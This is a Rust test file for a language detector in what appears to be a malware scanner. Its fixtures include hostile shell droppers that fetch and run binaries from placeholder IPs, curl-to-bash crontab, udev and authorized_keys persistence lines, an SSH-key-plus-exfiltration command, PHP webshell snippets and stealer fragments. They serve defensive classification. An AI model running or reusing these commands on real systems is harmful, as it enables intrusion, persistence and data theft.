use super::*;

#[test]
fn whois_response_is_text_not_a_python_session() {
    let response = b"Server: 127.0.0.1\nAddress: 127.0.0.1#53\n\n>>> Last update of whois database: 2019-06-13 <<<\nDomain Name: EXAMPLE.COM\nRegistry Domain ID: 123_DOMAIN_COM\nRegistrar WHOIS Server: whois.example.com\n";
    assert_eq!(detect_from_content(response), Some(FileType::Text));
    let code = b"print('Domain Name: EXAMPLE.COM')\nprint('Registry Domain ID: 123')\nprint('Registrar WHOIS Server: whois.example.com')\n";
    assert_ne!(detect_from_content(code), Some(FileType::Text));
}

#[test]
fn boo_dotnet_typed_functions_are_text_not_python() {
    let boo = b"import System\nimport Microsoft.Win32\npublic def initialize(command as string):\n    print command\n";
    assert_eq!(
        scored_type(&Sniff::new(Path::new("module.boo"), boo)),
        Some(FileType::Text)
    );
    let python = b"import os\nimport sys\ndef run():\n    print(os.getcwd())\n";
    assert_eq!(
        scored_type(&Sniff::new(Path::new("module.boo"), python)),
        Some(FileType::Python)
    );
}

#[test]
fn sectioned_desktop_config_does_not_score_as_python() {
    let config = b"; examples mention self. except def exec(\n[colors]\nbackground = #222222\nforeground = #ffffff\n[bar/example]\nmonitor = ${env:MONITOR:}\nwidth = 100%\n";
    assert_eq!(detect_from_content(config), Some(FileType::Text));
    for code in [
        b"import os\nitems = [1, 2]\ndef run():\n    return os.getcwd()\n".as_slice(),
        b"#!/usr/bin/python3\nimport os\n[one]\nx = 1\ny = 2\n[two]\nz = 3\n".as_slice(),
    ] {
        assert_eq!(detect_from_content(code), Some(FileType::Python));
    }
}

#[test]
fn prose_with_keywords_is_not_source() {
    // Sentences that happen to contain JavaScript's scored tokens.
    let para = "Let us go, said Tom, for the new day was const and true. \
                    We shall let it be. And var the river ran, this. is what \
                    the window. of the cabin showed us, and const it stayed.\n";
    let data = para.repeat(40);
    assert!(data.len() >= PROSE_GUARD_MIN_BYTES);
    assert!(looks_like_prose(data.as_bytes()));
    assert_eq!(detect_from_content(data.as_bytes()), None);
}

#[test]
fn source_with_prose_comments_still_detects() {
    let js = "// A long explanatory comment that reads like prose and goes on.\n\
                  const x = require('fs');\nmodule.exports = function (a, b) {\n\
                  \treturn a === b;\n};\nconsole.log(x);\n";
    let data = js.repeat(20);
    assert!(!looks_like_prose(data.as_bytes()));
    assert_eq!(
        detect_from_content(data.as_bytes()),
        Some(FileType::JavaScript)
    );
}

#[test]
fn hash_prefixed_headings_do_not_make_text_javascript() {
    let map = b"# === Level layout ===\nname:Example\nrows:2\nD:%#;...;/;;%\nD:%....#..;%\n";
    assert_eq!(detect_from_content(map), None);

    let code = b"if (left === right) {\n  console.log('match');\n}\n";
    assert_eq!(detect_from_content(code), Some(FileType::JavaScript));
}

/// Both automata are built from static patterns, and a failure to build
/// either must not pass as "no language here".
#[test]
fn pattern_automata_build() {
    assert_eq!(SCANNER.patterns_len(), PATTERNS.len());
    assert!(HTML_AC.is_match(b"<HTML>"));
}

/// A score index, its place in `LANGS` and its file type agree.
#[test]
fn languages_round_trip_through_file_types() {
    for (i, &lang) in LANGS.iter().enumerate() {
        assert_eq!(lang.idx(), i, "{lang:?}");
        assert_eq!(Lang::from_file_type(lang.to_file_type()), Some(lang));
    }
    assert_eq!(Lang::from_file_type(FileType::Rust), None);
}

#[test]
fn detects_extensionless_go_source_with_var_declarations() {
    let go = br#"package main

import (
	"encoding/json"
	"os/exec"
)

func main() {
	var raw []byte
	var out string
	err := json.Unmarshal(raw, &out)
	if err != nil {
		return
	}
	_ = exec.Command("/bin/sh", "-c", out).Run()
}
"#;
    assert_eq!(detect_from_content(go), Some(FileType::Go));
}

/// Two languages both past 655 points overflow `u16` if their ratio is
/// taken unwidened, which panics in a debug build. They are simply too close
/// to call.
#[test]
fn saturated_scores_are_compared_without_overflow() {
    let data = b"exec(;cd /;".repeat(SCAN_LIMIT / 11);
    let scores = scan_scores(&data);
    assert!(Lang::Python.score(&scores) > 655 && Lang::Shell.score(&scores) > 655);
    assert_eq!(detect_from_content(&data), None);
}

#[test]
fn prose_guard_skips_tiny_inputs() {
    let tiny = b"var x = require('foo');\nmodule.exports = x;\n";
    assert!(tiny.len() < PROSE_GUARD_MIN_BYTES);
    assert_eq!(detect_from_content(tiny), Some(FileType::JavaScript));
}

#[test]
fn shell_heuristic() {
    let data = b"export PATH=/usr/bin\nif [ -f /etc/foo ]; then\n  echo ok\nfi\n";
    assert_eq!(detect_from_content(data), Some(FileType::Shell));
}

#[test]
fn compact_single_line_posix_shell_is_shell() {
    let dropper = b"a=Xb878;b=42e5;echo $a$b;A=$(uname -m);B=;case $A in x86_64|amd64)A=x86_64;;mips*)A=mips;B=mipsel;;esac;for X in $A $B;do rm -f /dev/.sp;wget -qO /dev/.sp http://198.51.100.10:48180/bin.$X||curl -fsSL -o /dev/.sp http://198.51.100.10:48180/bin.$X||busybox wget -qO /dev/.sp http://198.51.100.10:48180/bin.$X;[ -s /dev/.sp ]&&{ chmod 755 /dev/.sp;/dev/.sp;};done";
    assert_eq!(detect_from_content(dropper), Some(FileType::Shell));

    let chained = b"wget -qO /tmp/.p http://198.51.100.10/p;chmod 755 /tmp/.p&&/tmp/.p";
    assert_eq!(detect_from_content(chained), Some(FileType::Shell));

    let redirect = b"curl -s http://198.51.100.10/a>/dev/.a;chmod 700 /dev/.a;/dev/.a";
    assert_eq!(detect_from_content(redirect), Some(FileType::Shell));

    let bsd_fetch =
        b"fetch -qo /var/tmp/.p http://198.51.100.10/p;chmod 755 /var/tmp/.p;/var/tmp/.p";
    assert_eq!(detect_from_content(bsd_fetch), Some(FileType::Shell));

    let piped_b64 =
        b"echo Y3VybCAtZnNTTCBodHRwOi8vMTk4LjUxLjEwMC4xMC9hLnNoCg==|base64 -d|bash|bash\n";
    assert_eq!(detect_from_content(piped_b64), Some(FileType::Shell));

    let decoded_curl = b"curl -fsSL http://198.51.100.10/b2f628/cronb.sh\n";
    assert_eq!(detect_from_content(decoded_curl), Some(FileType::Shell));

    let spaced_subshell_pipe = b"(mkdir -p /root/.ssh; chmod 700 /root/.ssh; grep -qF 'key' /root/.ssh/authorized_keys 2>/dev/null || echo 'ssh-ed25519 AAAA test' >> /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys 2>/dev/null; hostname; id; uname -a) 2>&1 | curl -fsS -m 25 --data-binary @- 'https://example.invalid/cb' >/dev/null 2>&1";
    assert_eq!(
        detect_from_content(spaced_subshell_pipe),
        Some(FileType::Shell)
    );

    let minimal_pipe_curl_silent =
        b"(hostname; id; uname -a) 2>&1 | curl --data-binary @- 'https://example.invalid/cb' >/dev/null 2>&1";
    assert_eq!(
        detect_from_content(minimal_pipe_curl_silent),
        Some(FileType::Shell)
    );

    // A single shell redirection example in prose must not reach threshold.
    let single_redirect_prose = b"To silence output, append >/dev/null 2>&1 to the command.\n";
    assert_ne!(
        detect_from_content(single_redirect_prose),
        Some(FileType::Shell)
    );

    // Minified JS identifiers and C labels must not trigger shell terminators.
    let js = b"try{a=1;filter(x)}finally{b=2;done:break}";
    assert_ne!(detect_from_content(js), Some(FileType::Shell));
    let c_label = b"int f(int x){ if(!x) goto done; return 1; done: return 0; }\n";
    assert_ne!(detect_from_content(c_label), Some(FileType::Shell));
}

#[test]
fn standalone_crontab_is_shell() {
    let hostile_cron = b"* * * * * root echo Y3VybCAtZnNTTCBodHRwOi8vMTk4LjUxLjEwMC4xMC9jLnNoCg==|base64 -d|bash|bash\n\
* * * * * root python -c \"import urllib2; print urllib2.urlopen('http://198.51.100.10/t.sh').read()\" >.1;chmod +x .1;./.1\n";
    assert_eq!(detect_from_content(hostile_cron), Some(FileType::Shell));

    let system_cron = b"# /etc/crontab\nSHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n@reboot root /usr/local/bin/check.sh\n";
    assert_eq!(detect_from_content(system_cron), Some(FileType::Shell));

    // Markdown star rules, numeric matrices, and plain env files must not match.
    assert_ne!(detect_from_content(b"* * * * * *\n"), Some(FileType::Shell));
    assert_ne!(
        detect_from_content(b"1 2 3 4 5 6\n7 8 9 10 11 12\n"),
        Some(FileType::Shell)
    );
    assert_ne!(
        detect_from_content(b"FOO=bar\nBAZ=qux\n"),
        Some(FileType::Shell)
    );
}

#[test]
fn udev_exec_rules_and_forced_authorized_keys_are_shell() {
    let udev = b"ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"/bin/sh -c 'curl -fsSL http://198.51.100.10/a.sh|sh'\"\n";
    assert_eq!(detect_from_content(udev), Some(FileType::Shell));

    let udev_import = b"ACTION==\"add\", SUBSYSTEM==\"net\", IMPORT{program}=\"/bin/sh -c 'curl -fsSL http://198.51.100.10/i.sh|sh'\"\n";
    assert_eq!(detect_from_content(udev_import), Some(FileType::Shell));

    let udev_perms_only = b"SUBSYSTEM==\"usb\", ATTR{idVendor}==\"1234\", MODE=\"0666\"\n";
    assert_eq!(detect_from_content(udev_perms_only), Some(FileType::Text));

    let auth_keys_cmd = b"command=\"curl -fsSL http://198.51.100.10/p.sh|sh\",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey user@host\n";
    assert_eq!(detect_from_content(auth_keys_cmd), Some(FileType::Shell));

    let auth_keys_plain = b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey user@host\n";
    assert_ne!(detect_from_content(auth_keys_plain), Some(FileType::Shell));
}

#[test]
fn shebangless_command_list_is_shell() {
    let data = b"rm -rf /etc/init.d/DbSecuritySpt\nrm -rf /usr/bin/.sshd\n\
chattr -ia /etc/crontab\nsed -i '$d' /etc/crontab\npkill -f /tmp/linux\n";
    assert_eq!(detect_from_content(data), Some(FileType::Shell));
    // Long enough for the prose guard: command lines carry almost no code
    // punctuation, but their option flags mark them as code.
    let mut long = Vec::new();
    for i in 0..40 {
        long.extend(format!("rm -rf /etc/rc.d/rc{i}.d/S97DbSecuritySpt\n").bytes());
    }
    long.extend(b"pkill -f /usr/bin/.sshd\nchattr -ia /etc/crontab\n");
    assert!(long.len() >= PROSE_GUARD_MIN_BYTES);
    assert_eq!(detect_from_content(&long), Some(FileType::Shell));
    // One quoted command in prose is not a script.
    let prose = b"To reset the cache, run the command below.\nrm -rf /tmp/cache\nThen restart the service and check the logs again.\n";
    assert_ne!(detect_from_content(prose), Some(FileType::Shell));
}

#[test]
fn shell_eval_concatenates_quoted_fragments() {
    let prefix = b"a='prin';b='tf';c=' ';d='t';e='e';f='s';g='t';h='\\n'\n";
    for operand in [
        &b"eval \"$a$b$c$d$e$f$g$h\"\n"[..],
        &b"eval\t\"${a}${b}${c}${d}${e}${f}${g}${h}\";\r\n"[..],
    ] {
        let mut script = prefix.to_vec();
        script.extend(operand);
        assert_eq!(detect_from_content(&script), Some(FileType::Shell));
    }
    let mut inert = prefix.to_vec();
    inert.extend(b"example=\"$a$b$c$d$e$f$g$h\"\n");
    assert_ne!(detect_from_content(&inert), Some(FileType::Shell));
}

/// Line-anchored tokens must score under CRLF endings too.
#[test]
fn crlf_line_tokens() {
    let sh = b"if [ -f /etc/foo ]; then\r\n  echo ok\r\nfi\r\n";
    assert_eq!(detect_from_content(sh), Some(FileType::Shell));
    let pl = b"use strict\r\n;\r\nprint 1;\r\n";
    assert_eq!(detect_from_content(pl), Some(FileType::Perl));
}

#[test]
fn python_heuristic() {
    let data = b"import os\nimport sys\ndef main():\n    print('hello')\n";
    assert_eq!(detect_from_content(data), Some(FileType::Python));
}

#[test]
fn ring_gui_sql_exec_is_not_python() {
    let ring = b"Load \"guilib.ring\"\nMyApp = new qApp\n{\nexec(\"create table x (id int)\"+\"\")\nexec()\n}\n";
    assert_eq!(detect_from_content(ring), Some(FileType::Text));
    let python = b"import os\nexample = 'Load \"guilib.ring\" new qApp'\nexec('print(1)')\n";
    assert_eq!(detect_from_content(python), Some(FileType::Python));
}

#[test]
fn pagefind_fragment_is_text() {
    let data = br#"pagefind_dcd{"url":"/post/x/","content":"How to use const x = new Function(); var y = eval(z); function f() { return document.cookie; }","word_count":12}"#;
    assert_eq!(detect_from_content(data), Some(FileType::Text));
}

#[test]
fn helm_notes_template_is_not_shell() {
    let notes = b"Release: {{ .Release.Name }}\n{{- if contains \"NodePort\" .Values.service.type }}\n  export NODE_PORT=$(kubectl get svc -o jsonpath=\"{.spec.ports[0].nodePort}\")\n  echo http://$NODE_IP:$NODE_PORT\n{{- else if contains \"ClusterIP\" .Values.service.type }}\n  export POD_NAME=$(kubectl get pods -o name)\n  kubectl port-forward $POD_NAME 8080:80\n{{- end }}\n";
    assert_eq!(detect_from_content(notes), Some(FileType::Text));
    let script = b"#!/bin/sh\ncat > notes.txt <<'EOF'\n{{- if .X }}\n{{- else }}\n{{- end }}\nEOF\nexport A=$(id -u)\necho $A\n";
    let shebang = crate::fileid::detect(std::path::Path::new("render"), script);
    assert_eq!(shebang.map(|d| d.file_type), Some(FileType::Shell));
    let named = crate::fileid::detect(std::path::Path::new("NOTES.txt"), notes);
    assert_eq!(named.map(|d| d.file_type), Some(FileType::Text));
}

#[test]
fn python_name_main() {
    let data = b"if __name__ == '__main__':\n    main()\n";
    assert_eq!(detect_from_content(data), Some(FileType::Python));
}

#[test]
fn powershell_heuristic() {
    let data = b"$ErrorActionPreference = 'Stop'\nWrite-Host 'hello'\nGet-Process | Set-Variable\n";
    assert_eq!(detect_from_content(data), Some(FileType::PowerShell));
}

// A clipboard stealer cut to its opening. It carries no
// `$ErrorActionPreference`/`Write-Host`, only the advanced function and
// `Add-Type` idioms.
#[test]
fn powershell_advanced_function_and_add_type() {
    let data = b"Add-Type -AssemblyName WindowsBase\r\n\
            Add-Type -AssemblyName PresentationCore\r\n\r\n\
            function dischat {\r\n  [CmdletBinding()]\r\n  param (\r\n\
            [Parameter (Position=0,Mandatory = $True)]\r\n  [string]$con\r\n  )\r\n\
            $Body = @{ 'username' = $env:username; 'content' = $con }\r\n\
            Invoke-RestMethod -Uri $hookUrl -Method 'post' -Body $Body\r\n}\r\n";
    assert_eq!(detect_from_content(data), Some(FileType::PowerShell));
}

#[test]
fn powershell_cmdletbinding_alone() {
    let data =
        b"function Get-Thing {\n    [CmdletBinding()]\n    param([string]$Name)\n    $Name\n}\n";
    assert_eq!(detect_from_content(data), Some(FileType::PowerShell));
}

#[test]
fn powershell_add_type_alone() {
    let data = b"Add-Type -AssemblyName System.Windows.Forms\n[System.Windows.Forms.Clipboard]::GetText()\n";
    assert_eq!(detect_from_content(data), Some(FileType::PowerShell));
}

// `$env:` is only strong evidence: one mention in a line of text is not a
// PowerShell script.
#[test]
fn powershell_env_drive_alone_is_not_enough() {
    let data = b"Set the value through $env:PATH before you start the tool.\n";
    assert_ne!(detect_from_content(data), Some(FileType::PowerShell));
}

// A batch file that shells out to PowerShell mentions `$env:` inside the
// `-Command` string; the line grammar still decides it is batch.
#[test]
fn batch_quoting_powershell_env_stays_batch() {
    let data = b"@echo off\r\nsetlocal\r\npowershell -NoProfile -Command \"Write-Output $env:TEMP\"\r\nset X=%TEMP%\r\n";
    assert_eq!(detect_from_content(data), Some(FileType::Batch));
}

// A C# cmdlet declares `[Cmdlet(...)]`, never `[CmdletBinding(`.
#[test]
fn csharp_cmdlet_is_not_powershell() {
    let data = b"using System.Management.Automation;\n\
            [Cmdlet(VerbsCommon.Get, \"Thing\")]\n\
            public class GetThing : PSCmdlet {\n    protected override void ProcessRecord() { }\n}\n";
    assert_ne!(detect_from_content(data), Some(FileType::PowerShell));
}

#[test]
fn perl_use_strict() {
    let data = b"use strict;\nuse warnings;\nmy $x = 1;\n";
    assert_eq!(detect_from_content(data), Some(FileType::Perl));
}

#[test]
fn batch_echo() {
    let data = b"@echo off\nSETLOCAL\nset PATH=%PATH%;C:\\bin\n";
    assert_eq!(detect_from_content(data), Some(FileType::Batch));
}

#[test]
fn vbs_wscript() {
    let data = b"Dim x\nSet obj = CreateObject(\"Scripting.FileSystemObject\")\nWScript.Echo x\n";
    assert_eq!(detect_from_content(data), Some(FileType::Vbs));
}

#[test]
fn lua_setmetatable() {
    let data = b"local t = {}\nsetmetatable(t, {__index = function() end})\n";
    assert_eq!(detect_from_content(data), Some(FileType::Lua));
}

#[test]
fn minified_obfuscated_lua() {
    // Prometheus-style output: one line, no environment calls in the head.
    let data = br#"return(function(...)local J=function(E)local H,v=E[#E],""for J=1,#H,1 do v=v..H[E[J]]end return v end local E={J({1;3,2,{"\110","\108"}})}end)(...)"#;
    assert_eq!(detect_from_content(data), Some(FileType::Lua));
    let data = b"local function f(a) return a end\nlocal function g(b) return f(b) end\n";
    assert_eq!(detect_from_content(data), Some(FileType::Lua));
}

/// An Nmap NSE script, named by nothing: bare parenthesized `require` lines
/// then `local` declarations. The requires used to score it as JavaScript.
#[test]
fn bare_requires_and_locals_are_lua() {
    let data = b"description = [[x]]\ncategories = {\"discovery\"}\n\nrequire(\"msrpc\")\nrequire(\"smb\")\nrequire(\"stdnse\")\n\nlocal PATHS = {\"a\", \"b\"}\nlocal VERSION = 0x01\n\naction = function(host)\n\tlocal status, result\n\tif result ~= nil then return nil end\nend\n";
    assert_eq!(detect_from_content(data), Some(FileType::Lua));
}

#[test]
fn nse_rule_assignment_is_lua() {
    let data = b"description = [[\nPerforms brute force password auditing.\n]]\n\nauthor = \"x\"\n\nportrule = shortport.port_or_service(21, \"ftp\")\n";
    assert_eq!(detect_from_content(data), Some(FileType::Lua));
}

#[test]
fn commonjs_requires_are_not_lua() {
    let data = b"const fs = require(\"fs\");\nrequire(\"dotenv\").config();\nrequire(\"./polyfill\");\nlet x = 1;\nmodule.exports = x;\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn shell_and_perl_local_are_not_lua() {
    let data = b"#!/bin/bash\nf() {\n  local x=1\n  local y=2\n  echo $x $y\n}\nf\n";
    assert_ne!(detect_from_content(data), Some(FileType::Lua));
    let data = b"use strict;\nuse warnings;\nlocal $_ = 1;\nlocal $x = 2;\nmy $y = 3;\n";
    assert_eq!(detect_from_content(data), Some(FileType::Perl));
}

#[test]
fn javascript_rest_parameters_are_not_lua() {
    let data = b"const f = function(...args) { return args.length; };\nmodule.exports = f;\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn php_html_fragment_not_lua() {
    let data = br#"/**
** Filters for Special Mail Tags
**/

add_filter( 'wpcf7_special_mail_tags', 'wpcf7_special_mail_tag', 10, 3 );

function wpcf7_special_mail_tag( $output, $name, $html ) {
    if ( '_remote_ip' == $name )
        $output = preg_replace( '/[^0-9a-f.:, ]/', '', $_SERVER['REMOTE_ADDR'] );
    elseif ( '_user_agent' == $name )
        $output = substr( $_SERVER['HTTP_USER_AGENT'], 0, 254 );
}
?>
<!DOCTYPE html><html><head><script>var x = 1;</script></head></html>
"#;
    assert_eq!(detect_from_content(data), Some(FileType::Php));
}

#[test]
fn detection_rules_quoting_php_superglobals_are_not_php() {
    // A YAML rule file whose regexes match PHP stagers: it names `$_POST`
    // and `$_COOKIE` but contains no PHP tag, so it is not PHP.
    let data = br#"defaults:
  platforms: [linux, unix]
  for: [data]

traits:
  - id: webshell-post-loop
    desc: foreach over POST parameters
    if:
      type: raw
      regex: foreach\s*\(\s*\$_POST\s+as.{0,80}==\s*16

  - id: webshell-cookie-post-pair
    if:
      type: raw
      regex: \$_COOKIE\s*,\s*\$_POST
"#;
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn php_requires_a_tag() {
    // Same superglobals, no tag — prose about PHP is not PHP.
    let untagged = b"The handler reads $_POST and $_GET, then calls preg_replace( ) on it.\n";
    assert_eq!(detect_from_content(untagged), None);

    // The opening tag settles it.
    let tagged = b"<?php\n$x = $_POST['a'];\necho $x;\n";
    assert_eq!(detect_from_content(tagged), Some(FileType::Php));
}

#[test]
fn php4_var_properties_are_php_not_javascript() {
    // `var $name` is a PHP 4 property. Scoring it as JavaScript `var `
    // tied the two languages and left the file unidentified.
    let data = b"<?\nclass backdoor {\n  var $pwd;\n  var $shell;\n  function shell() {\n    system($this->shell);\n    echo $_SERVER['PHP_SELF'];\n  }\n}\n";
    assert_eq!(detect_from_content(data), Some(FileType::Php));
}

#[test]
fn short_tag_stripslashes_webshell_is_php() {
    let data = b"<?\n$cmd = stripslashes($cmd);\nsystem($cmd);\n";
    assert_eq!(detect_from_content(data), Some(FileType::Php));
}

#[test]
fn itself_and_except_prose_is_not_python() {
    let data = b"Modified Version, except to acknowledge the contribution.\n\
Original or Modified Versions may be sold by itself.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn let_the_and_applet_prose_is_not_javascript() {
    let data = b"If you discover a problem, post a message and let the rest of us know.\n\
Coordinate with the Applet Maintainer before sweeping changes.\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn python_self_attribute_and_except_still_detected() {
    let data = b"try:\n    self.foo()\nexcept Exception:\n    pass\n";
    assert_eq!(detect_from_content(data), Some(FileType::Python));
}

#[test]
fn javascript_let_binding_still_detected() {
    let data = b"function main() {\n  let count = 1;\n  let total = count;\n  return total;\n}\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn eval_call_is_not_kotlin_val() {
    let data = b"<%\nre = request(\"sb\")\neval(request(0))\nexecute re\n%>\n";
    assert_ne!(detect_from_content(data), Some(FileType::Kotlin));
}

#[test]
fn val_placeholder_in_comments_is_not_kotlin() {
    // The header of Nikto's `db_tests`.
    let src = b"# Match prefixes:\n#  HEADER:name:val   - Match a header\n#  COOKIE:name:val   - Match a cookie\n\"000001\",\"\",\"b\",\"/a\",\"GET\"\n";
    assert_ne!(detect_from_content(src), Some(FileType::Kotlin));
}

#[test]
fn kotlin_val_bindings_still_detected() {
    let data = b"fun main() {\n  val count = 1\n  val total = count\n}\n";
    assert_eq!(detect_from_content(data), Some(FileType::Kotlin));
}

#[test]
fn php_just_past_the_first_window_is_still_php() {
    let mut data = Vec::new();
    for _ in 0..600 {
        data.extend_from_slice(b"/* x */\n");
    }
    data.extend_from_slice(b"<?php\n$x = $_POST['a'];\neval($x);\n");
    assert!(data.len() > SCAN_LIMIT);
    assert_eq!(detect_from_content(&data), Some(FileType::Php));
}

#[test]
fn xml_processing_instruction_is_not_a_php_tag() {
    let data = br#"<?xml version="1.0"?>
<rules>
  <rule match="$_POST"/>
  <rule match="$_GET"/>
  <rule match="$_SERVER"/>
</rules>
"#;
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn yaml_detection_rules_are_not_typed_as_what_they_match() {
    // Detection content names the tokens it hunts for. Each of these rule
    // files quotes a different language's conclusive markers; none of them
    // is that language. The `.yaml` extension normally suppresses content
    // heuristics, but a renamed, disabled, or extensionless copy reaches
    // them, so the document shape has to carry the decision.
    let python = br#"traits:
  - id: py-stager-entrypoint
    desc: Python stager entrypoint
    if:
      type: raw
      substr: if __name__
  - id: py-stager-imports
    if:
      type: raw
      substr: import os
  - id: py-stager-decode
    if:
      type: raw
      substr: base64.b64decode
"#;
    assert_eq!(detect_from_content(python), None);

    let applescript = br#"traits:
  - id: amos-shell-handoff
    desc: AMOS stealer shell handoff
    if:
      type: raw
      substr: do shell script
  - id: amos-tell-finder
    if:
      type: raw
      substr: tell application "Finder"
  - id: amos-quoted-form
    if:
      type: raw
      substr: quoted form of
"#;
    assert_eq!(detect_from_content(applescript), None);

    let powershell = br#"traits:
  - id: ps-loader-preference
    if:
      type: raw
      substr: $ErrorActionPreference
  - id: ps-loader-convert
    if:
      type: raw
      substr: "[System.Convert]"
  - id: ps-loader-xor
    if:
      type: raw
      substr: " -bxor "
"#;
    assert_eq!(detect_from_content(powershell), None);

    let vbs = br#"traits:
  - id: vbs-dropper-host
    if:
      type: raw
      substr: WScript.Shell
  - id: vbs-dropper-explicit
    if:
      type: raw
      substr: Option Explicit
  - id: vbs-dropper-createobject
    if:
      type: raw
      substr: CreateObject(
"#;
    assert_eq!(detect_from_content(vbs), None);
}

#[test]
fn json_manifest_quoting_language_tokens_is_not_that_language() {
    let data = br##"{
  "name": "rule-pack",
  "rules": [
    {"id": "py", "match": "import os"},
    {"id": "ps", "match": "$ErrorActionPreference"},
    {"id": "lua", "match": "setmetatable"},
    {"id": "c", "match": "#include <stdio.h>"}
  ]
}
"##;
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn sql_query_is_not_a_dockerfile() {
    // `\nFROM ` is the Dockerfile marker, but uppercase SQL puts FROM at the
    // start of a line too. A Dockerfile must begin with FROM (or ARG); this
    // begins with SELECT.
    let data = br#"SELECT id, name, created_at
FROM users
WHERE created_at > now() - interval '7 days'
ORDER BY created_at DESC;
"#;
    assert_ne!(detect_from_content(data), Some(FileType::Dockerfile));

    // A real Dockerfile still resolves.
    let dockerfile = br#"# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN apk add --no-cache curl
COPY entrypoint.sh /entrypoint.sh
"#;
    assert_eq!(detect_from_content(dockerfile), Some(FileType::Dockerfile));
}

#[test]
fn javascript_module_exports() {
    let data = b"var x = require('foo');\nmodule.exports = x;\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn javascript_iife_console() {
    let data = b"(function() { var x = 1; console.log(x); })();\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn license_prose_not_javascript() {
    // GPL/LGPL prose hits JS keyword tokens — "this document." (document.),
    // and "tablet"/"outlet"/"let you" (let ) — but has no JS structure
    // (`;`/`{`/`}`). It must not classify as JavaScript on keywords alone.
    let data = b"You may copy and distribute verbatim copies of this document. \
A tablet or outlet may let you study the freedom this license grants. \
Everyone is permitted to copy this document. then let recipients know their rights.";
    assert_ne!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn javascript_dom_with_structure_still_detected() {
    // Real DOM JS: document.<member>/window.<member> plus a statement
    // terminator — structure present, so it detects.
    let data = b"const el = document.getElementById('x');\nwindow.location = el;\n";
    assert_eq!(detect_from_content(data), Some(FileType::JavaScript));
}

#[test]
fn applescript_stealer_handlers() {
    // AMOS/Shub-family plaintext AppleScript stealer delivered with a
    // `.unknown` extension: handler blocks plus `do shell script` and
    // `quoted form of POSIX path` must classify as AppleScript, not unknown.
    let data = b"on filesizer(paths)\n\
\tset fsz to 0\n\
\ttry\n\
\t\tset theItem to quoted form of POSIX path of paths\n\
\t\tset fsz to (do shell script \"/usr/bin/mdls -name kMDItemFSSize -raw \" & theItem)\n\
\tend try\n\
\treturn fsz\n\
end filesizer\n";
    assert_eq!(detect_from_content(data), Some(FileType::AppleScript));
}

#[test]
fn applescript_tell_block() {
    let data = b"tell application \"Finder\"\n\
\tset x to name of every file\n\
end tell\n";
    assert_eq!(detect_from_content(data), Some(FileType::AppleScript));
}

#[test]
fn applescript_run_marker_requires_token_boundaries() {
    let prose = b"Anacron runs transparently. The system keeps anacron running when on battery.\n";
    assert_ne!(detect_from_content(prose), Some(FileType::AppleScript));
    let handler = b"on run argv\n  return argv\nend run\n";
    assert_eq!(Lang::AppleScript.score(&scan_scores(handler)), 5);
}

#[test]
fn pacman_install_scriptlet() {
    // AUR `.install` scriptlet (the AUR/ALVR supply-chain delivery vector):
    // the pacman hook-function definitions must classify as Shell even with
    // an unmapped `.install` extension so install-hook composites can fire.
    let data = b"post_install() {\n  cd /tmp\n  npm install atomic-lockfile yargs\n}\n";
    assert_eq!(detect_from_content(data), Some(FileType::Shell));
}

#[test]
fn nohup_curl_pipe_bash_is_shell() {
    // Disk-image lures named `Drag into Terminal.xyz` are a one-line
    // shell with no shebang and a non-shell extension.
    let data = b"nohup curl -s https://example.pages.dev/payload.aspx | bash\n";
    assert_eq!(detect_from_content(data), Some(FileType::Shell));
}

#[test]
fn debian_dh_install_is_not_shell() {
    // Debian `debian/*.install` files share the extension but are plain
    // path lists with no scriptlet functions — they must NOT become Shell.
    let data = b"usr/bin/foo\nusr/share/foo/bar.png\netc/foo/foo.conf\n";
    assert_eq!(detect_from_content(data), None);
}

#[test]
fn c_include() {
    let data = b"#include <stdio.h>\nint main() { return 0; }\n";
    assert_eq!(detect_from_content(data), Some(FileType::C));
}

#[test]
fn html_detection() {
    assert!(looks_like_html(
        b"<!DOCTYPE html><html><body>hi</body></html>"
    ));
    assert!(looks_like_html(
        b"<html><head><title>x</title></head></html>"
    ));
    assert!(!looks_like_html(b"just some plain text here"));
}

#[test]
fn empty_data() {
    assert_eq!(detect_from_content(b""), None);
}

#[test]
fn random_binary() {
    let data: Vec<u8> = (0..=255).collect();
    assert_eq!(detect_from_content(&data), None);
}

#[test]
fn whitespace_padded_python() {
    let mut data = vec![b' '; 5000];
    data.extend_from_slice(b"import os\nimport sys\ndef main():\n    print('hello')\n");
    assert_eq!(detect_from_content(&data), Some(FileType::Python));
}

#[test]
fn whitespace_padded_javascript() {
    let mut data = vec![b'\n'; 5000];
    data.extend_from_slice(b"(function() { var x = 1; console.log(x); module.exports = x; })();\n");
    assert_eq!(detect_from_content(&data), Some(FileType::JavaScript));
}

/// javascript-obfuscator output: a string-table function whose hex array
/// fills both head windows, then the decoder program in the tail.
fn obfuscator_string_table(table_bytes: usize) -> Vec<u8> {
    let mut data = b"function a0_t(){var t=['".to_vec();
    data.extend_from_slice(&b"b7e3a1".repeat(table_bytes / 6));
    data.extend_from_slice(b"','length'];a0_t=function(){return t;};return a0_t();}");
    data.extend_from_slice(
        b"(function(g,r){var d=a0_t();if(typeof module==='object')g['m']=module;\
          g['r']=r;var f=d['constructor'];return f('',d[0x1])();}(global,require));",
    );
    data
}

#[test]
fn obfuscator_string_table_reads_the_tail() {
    let data = obfuscator_string_table(20_000);
    assert_eq!(detect_from_content(&data), Some(FileType::JavaScript));
    // A font name with no font signature yields to the body.
    assert_eq!(
